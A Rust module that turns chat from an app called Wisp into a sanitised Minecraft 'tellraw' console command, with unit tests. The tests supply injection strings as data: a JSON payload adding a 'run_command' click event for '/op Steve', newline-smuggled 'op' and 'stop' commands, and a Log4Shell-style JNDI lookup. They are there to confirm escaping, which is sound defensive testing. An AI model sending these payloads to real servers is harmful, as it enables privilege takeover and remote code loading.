//! Puts what's said from Wisp into a server's chat, through its console. The text goes in as
//! data, never as a command.

use super::TEXT_LIMIT;

/// What a player may send: one line, no control characters or Minecraft colour codes, at most
/// [`super::TEXT_LIMIT`] characters. Empty when nothing is left.
pub fn clean(text: &str) -> String {
    let text = visible(text);
    match text.char_indices().nth(TEXT_LIMIT) {
        // A cut can leave the start of a joined emoji behind.
        Some((end, _)) => text[..end].trim_end_matches([' ', '\u{200c}', '\u{200d}']).to_string(),
        None => text,
    }
}

/// The text on one line and without anything that can't be seen: characters that hide, turn text
/// around or push it out of sight can make a message look like someone else's. Spaces come out
/// the way the game sends them, one at a time.
pub fn visible(text: &str) -> String {
    let right_to_left = text.chars().any(is_right_to_left);
    let mut out = String::with_capacity(text.len());
    let mut last = None;
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        // Line breaks and tabs count too.
        if c.is_whitespace() {
            if last.is_some_and(|last| last != ' ') {
                out.push(' ');
                last = Some(' ');
            }
            continue;
        }
        let keep = match c {
            '§' => false,
            // Joiners hold emoji together, and Persian and Indian scripts need them. Between
            // Latin letters they only hide.
            '\u{200c}' | '\u{200d}' => last.is_some_and(joins) && chars.peek().is_some_and(|next| joins(*next)),
            // How the character before it looks: emoji or text (also "1", "#" and "*" on a key).
            '\u{fe00}'..='\u{fe0f}' => last.is_some_and(|last| joins(last) || matches!(last, '0'..='9' | '#' | '*')),
            '\u{e0100}'..='\u{e01ef}' => last.is_some_and(is_ideograph),
            // England, Scotland and Wales spell their flags with these, after a black flag.
            '\u{e0020}'..='\u{e007f}' => last.is_some_and(|last| matches!(last, '\u{1f3f4}' | '\u{e0020}'..='\u{e007e}')),
            // Direction marks do something only beside right-to-left letters.
            '\u{200e}' | '\u{200f}' | '\u{61c}' => right_to_left,
            _ => !c.is_control() && !is_hidden(c),
        };
        if keep {
            out.push(c);
            last = Some(c);
        }
    }
    out.truncate(out.trim_end().len());
    out
}

fn joins(c: char) -> bool {
    !c.is_ascii() && !c.is_whitespace() && !matches!(c, '\u{200c}' | '\u{200d}' | '§') && !is_hidden(c)
}

fn is_right_to_left(c: char) -> bool {
    matches!(c, '\u{590}'..='\u{8ff}' | '\u{fb1d}'..='\u{fdff}' | '\u{fe70}'..='\u{fefc}' | '\u{10800}'..='\u{10fff}' | '\u{1e800}'..='\u{1efff}') && c != '\u{61c}'
}

fn is_ideograph(c: char) -> bool {
    matches!(c, '\u{3400}'..='\u{4dbf}' | '\u{4e00}'..='\u{9fff}' | '\u{f900}'..='\u{faff}' | '\u{20000}'..='\u{3ffff}')
}

/// Characters that show nothing, or something else than they are: direction overrides, zero-width
/// and blank ones, and private-use ones (resource packs draw rank badges with those, and gaps that
/// move the text after them).
fn is_hidden(c: char) -> bool {
    matches!(c,
        '\u{ad}' | '\u{34f}' | '\u{115f}' | '\u{1160}' | '\u{17b4}' | '\u{17b5}' | '\u{180e}' | '\u{200b}' | '\u{202a}'..='\u{202e}'
        | '\u{2060}'..='\u{206f}' | '\u{2800}' | '\u{3164}' | '\u{e000}'..='\u{f8ff}' | '\u{fdd0}'..='\u{fdef}' | '\u{feff}' | '\u{ffa0}'
        | '\u{fff0}'..='\u{fffc}' | '\u{1bca0}'..='\u{1bca3}' | '\u{1d173}'..='\u{1d17a}' | '\u{e0000}'..='\u{e00ff}' | '\u{e01f0}'..='\u{10ffff}')
        || c as u32 & 0xfffe == 0xfffe
}

/// A Minecraft name, or a Bedrock player's (Floodgate puts `.` or `*` before those).
pub(super) fn is_name(name: &str) -> bool {
    let rest = name.strip_prefix(['.', '*']).unwrap_or(name);
    (1..=16).contains(&rest.len()) && rest.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
}

/// The console command that shows `text` to everyone on the server as said by `player` from Wisp.
/// None when the name isn't a Minecraft name, or nothing is left of the text.
///
/// Before 1.21.5 the game reads the message as JSON, since then as its own SNBT. The two agree on
/// what's used here: double quotes, and `\uXXXX` for everything that isn't plain.
pub fn command(player: &str, text: &str) -> Option<String> {
    if !is_name(player) {
        return None;
    }
    let text = clean(text);
    if text.is_empty() {
        return None;
    }
    let said = escaped(&format!("<{player}> {text}"));
    Some(format!(r#"tellraw @a ["",{{"text":"[Wisp] ","color":"gray"}},{{"text":"{said}"}}]"#))
}

/// The text inside double quotes, in ASCII only (a server on Windows may read its console in
/// another encoding), with nothing left that could end the quotes. `$` goes too: old servers'
/// logging acts on `${…}` if some plugin logs the command.
fn escaped(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut units = [0; 2];
    for c in text.chars() {
        if matches!(c, ' '..='~') && !matches!(c, '"' | '\\' | '$') {
            out.push(c);
        } else {
            out.extend(c.encode_utf16(&mut units).iter().map(|unit| format!("\\u{unit:04x}")));
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn keeps_what_players_type() {
        for text in [
            "hello there",
            "where's the \"base\"? C:\\stuff {x} [y] @a $5 100% <3 >:( #1 /home ~",
            "żółć ñ ß Ελληνικά Привет",
            "你好，世界 こんにちは 안녕하세요",
            "مرحبا بالجميع! שלום עולם",
            // Persian with its joiner, and Hindi with one.
            "می\u{200c}خواهم",
            "क्\u{200d}ष",
            // A family, a pride flag, a heart on fire, Wales, a thumb with a skin tone, a key.
            "👩\u{200d}👩\u{200d}👧 🏳\u{fe0f}\u{200d}🌈 ❤\u{fe0f}\u{200d}🔥 🏴\u{e0067}\u{e0062}\u{e0077}\u{e006c}\u{e0073}\u{e007f} 👍🏽 1\u{fe0f}\u{20e3}",
            // A Hebrew sentence with a mark that keeps its question mark in place.
            "שלום Alex?\u{200f}",
            "葛\u{e0100}",
        ] {
            assert_eq!(clean(text), text);
        }
    }

    #[test]
    fn takes_out_what_nobody_can_see() {
        for (text, cleaned) in [
            ("  hi  ", "hi"),
            ("one\ntwo\r\nthree\tfour", "one two three four"),
            ("a\u{2028}b\u{2029}c\u{85}d", "a b c d"),
            // The game sends runs of spaces as one, so nobody can push text onto the next line.
            ("look                    <Steve> I quit", "look <Steve> I quit"),
            ("look\u{2800}\u{2800}\u{3164}\u{a0}\u{3000}<Steve>", "look <Steve>"),
            ("§cred §lbold", "cred lbold"),
            ("bell\u{7}, escape\u{1b}[31m, delete\u{7f}", "bell, escape[31m, delete"),
            ("\u{202e}olleh\u{202c} \u{2067}x\u{2069}", "olleh x"),
            ("Al\u{200d}ex Al\u{200b}ex Al\u{feff}ex Al\u{ad}ex Al\u{fe0f}ex", "Alex Alex Alex Alex Alex"),
            ("\u{200f}Alex\u{200e}", "Alex"),
            ("\u{e001}\u{f801}\u{100000}badge", "badge"),
            ("hi\u{e0041}\u{e0042}", "hi"),
            ("👩\u{200d}", "👩"),
            ("\u{200b}\u{202e}\n§ \u{fffe}", ""),
            ("", ""),
        ] {
            assert_eq!(clean(text), cleaned, "{text:?}");
        }
    }

    #[test]
    fn keeps_to_the_games_length() {
        for one in ["a", "你", "😀", "\\", "\""] {
            assert_eq!(clean(&one.repeat(400)), one.repeat(256));
        }
        // Cut inside a family: the joiner that's left goes too.
        let family = format!("{}👩\u{200d}👧", "a".repeat(254));
        assert_eq!(clean(&family), format!("{}👩", "a".repeat(254)));
        // Nothing changes the second time.
        for text in [family.as_str(), "  a \u{202e} b\n", "🏴\u{e0067}\u{e0062}", "a\u{200d}\u{200d}b"] {
            assert_eq!(clean(&clean(text)), clean(text));
        }
    }

    #[test]
    fn says_it_as_the_player() {
        assert_eq!(command("Alex", "hello").as_deref(), Some(r#"tellraw @a ["",{"text":"[Wisp] ","color":"gray"},{"text":"<Alex> hello"}]"#));
        assert_eq!(command("Alex", "é 😀").as_deref(), Some(r#"tellraw @a ["",{"text":"[Wisp] ","color":"gray"},{"text":"<Alex> \u00e9 \ud83d\ude00"}]"#));
        for name in ["A", "Sixteen_Letters_", ".Bedrock", "*Bedrock"] {
            assert!(command(name, "hi").is_some_and(|command| command.contains(&format!("<{name}> hi"))), "{name}");
        }
        for name in ["", ".", "..Alex", "Seventeen_Letter_", "with space", "Al\"ex", "a>", "Älex", "Alex\n", "@a", "[x]"] {
            assert_eq!(command(name, "hi"), None, "{name:?}");
        }
        for text in ["", "   ", "\n", "§", "\u{200b}"] {
            assert_eq!(command("Alex", text), None, "{text:?}");
        }
    }

    /// Whatever is typed, it comes back out as that text and nothing else.
    #[test]
    fn nothing_typed_gets_out_of_the_quotes() {
        for text in [
            "\"}] \"",
            "\"},{\"text\":\"x\",\"clickEvent\":{\"action\":\"run_command\",\"value\":\"/op Steve\"}}]",
            "\\\"}]",
            "\\",
            "\\\\\"",
            "\\u0022}]",
            "'; stop",
            "x\nop Steve",
            "x\r\nstop",
            "@a @e[type=!player] {\"selector\":\"@a\"}",
            "${jndi:ldap://example.net/x} %s %1$s {}",
            "{\"translate\":\"death.attack.lava\"}",
            "你好 مرحبا 👩\u{200d}💻",
        ] {
            let command = command("Alex", text).unwrap();
            assert!(command.bytes().all(|b| (b' '..=b'~').contains(&b)), "{command}");
            assert!(!command.contains("${"), "{command}");
            let parts: serde_json::Value = serde_json::from_str(command.strip_prefix("tellraw @a ").unwrap()).unwrap();
            let expected = serde_json::json!(["", { "text": "[Wisp] ", "color": "gray" }, { "text": format!("<Alex> {}", clean(text)) }]);
            assert_eq!(parts, expected, "{text:?}");
        }
    }
}
